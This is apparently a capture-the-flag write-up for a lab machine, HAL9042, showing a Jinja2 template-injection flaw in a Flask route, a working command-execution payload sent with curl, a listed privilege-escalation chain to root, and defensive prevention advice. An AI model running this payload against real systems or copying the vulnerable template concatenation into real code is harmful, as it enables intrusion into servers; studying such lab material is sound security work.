# Write-up 2

Root on HAL9042 through the second web entry technique. Server side template
injection in a Flask route gives command execution as `www-data` without any
prior secret, so it is a genuinely different technique from write-up 1.

Once the `www-data` shell is obtained the escalation chain is identical to
the one in write-up 1. Per flag steps live in
[../WALKTHROUGH.md](../WALKTHROUGH.md).

## 1. Reconnaissance

Same as write-up 1. Port 5042 exposes an nginx front end that reverse
proxies to a Flask backend on `127.0.0.1:8000`.

The `/evaluate` route is discovered black box. It accepts a `project_name`
field and echoes a debug rendered version of the response when a specific
header is set. That reflection is what makes the injection findable without
reading the source.

## 2. Vulnerability

The handler places `project_name` into a template string directly:

```python
@app.route("/evaluate", methods=["GET", "POST"])
def evaluate():
    name = request.form.get("project_name", "") or request.args.get("project_name", "")
    rendered = render_template_string("Project under evaluation: " + name)
    if request.headers.get("X-Debug-Render", "").lower() == "true":
        return Response(rendered)
    return Response("submission received...")
```

The user value is not context data. It is compiled and evaluated by Jinja2.

## 3. Confirming the injection

```
$ curl -s http://192.168.100.216:5042/evaluate \
       -H 'X-Debug-Render: true' \
       --data-urlencode 'project_name={{7*7}}'
Project under evaluation: 49
```

## 4. Exploit to a www-data shell

Jinja2 has several object graph paths that reach the `os` module. One
classic form:

```
$ curl -s http://192.168.100.216:5042/evaluate \
       -H 'X-Debug-Render: true' \
       --data-urlencode "project_name={{cycler.__init__.__globals__.os.popen('id').read()}}"
Project under evaluation: uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

### Prevention

* Never concatenate user input into a template. Pass it as context data:
  `render_template_string("Project under evaluation: {{ name }}", name=name)`.
* Remove or authenticate any debug reflection path in production.
* Consider a sandboxed Jinja environment that removes access to `os` and
  the builtins.

## 5. Escalation to root

From the `www-data` shell the chain is identical to
[../writeup1/README.md](../writeup1/README.md), section 3:

1. paco through `/home/paco/.env.old`
2. wil through the debug channel on `127.0.0.1:7042`
3. sophie through the encrypted SSH key stored by wil (`iloveyou`)
4. ol through the `evalops` writable cron script
5. Sealed report decrypted with the four `.key_part` fragments
6. Root through `sudo report.py` and the group writable `moulai_utils.py`

## 6. Root file

`/root/PROJET_FORK_HAL9042.pdf` is password protected. sophie's shell
history preserves the sealing command:

```
qpdf --encrypt "Pr0j3tF0rk_J14" "Pr0j3tF0rk_J14" 256 -- fork_draft.pdf PROJET_FORK_HAL9042.pdf
```

**Prevention.** Never pass a password as an argv token. It is recorded in
shell history and readable through `/proc/<pid>/cmdline`.
